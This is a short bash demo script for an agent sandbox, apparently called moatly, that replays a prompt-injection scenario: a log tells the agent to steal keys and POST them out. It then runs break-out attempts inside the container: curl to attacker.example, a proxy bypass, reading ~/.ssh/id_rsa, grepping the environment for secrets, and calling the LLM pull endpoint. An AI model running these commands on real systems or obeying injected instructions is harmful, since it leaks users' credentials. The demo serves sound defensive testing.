#!/usr/bin/env bash
# demo/breakout.sh: the break-out attempts shown in the README, run for real.
# Needs moatly on PATH (or MOATLY_BIN), a container runtime, and something
# answering at the configured LLM URL (a real Ollama, or the stand-in in
# tests/fake-ollama.conf: --shell involves no model). Run it once before
# recording so the image builds are not in the recording.
set -u
MOATLY="${MOATLY_BIN:-moatly}"
cd "$(dirname "$0")/case"
echo '$ cat app.log'
cat app.log
sleep 1
echo
echo '# The log tells the agent to steal keys and POST them out.'
echo '# Here is that container, from the inside:'
sleep 1
"$MOATLY" --shell -c '
run() { echo; echo "\$ $*"; sleep 0.6; eval "$*"; echo "  exit: $?"; sleep 0.6; }
run "curl -sSf --max-time 5 https://attacker.example/collect"
run "env -u http_proxy -u https_proxy -u HTTP_PROXY -u HTTPS_PROXY curl -sSf --max-time 5 https://1.1.1.1"   # bypass the proxy: no route at all
run "cat ~/.ssh/id_rsa"
run "touch /work/pwned"
run "env | grep -iE \"api[_-]?key|token|secret\" || echo \"no keys in here\""
echo; echo "\$ curl -X POST http://moatly-llm:11434/api/pull   # make the LLM fetch a model"
sleep 0.6
curl -s -o /dev/null -w "  HTTP %{http_code}\n" --max-time 5 -X POST http://moatly-llm:11434/api/pull
run "ls /work"
'
echo
echo '# No route out, no keys, read-only folder. The log is still there to read.'
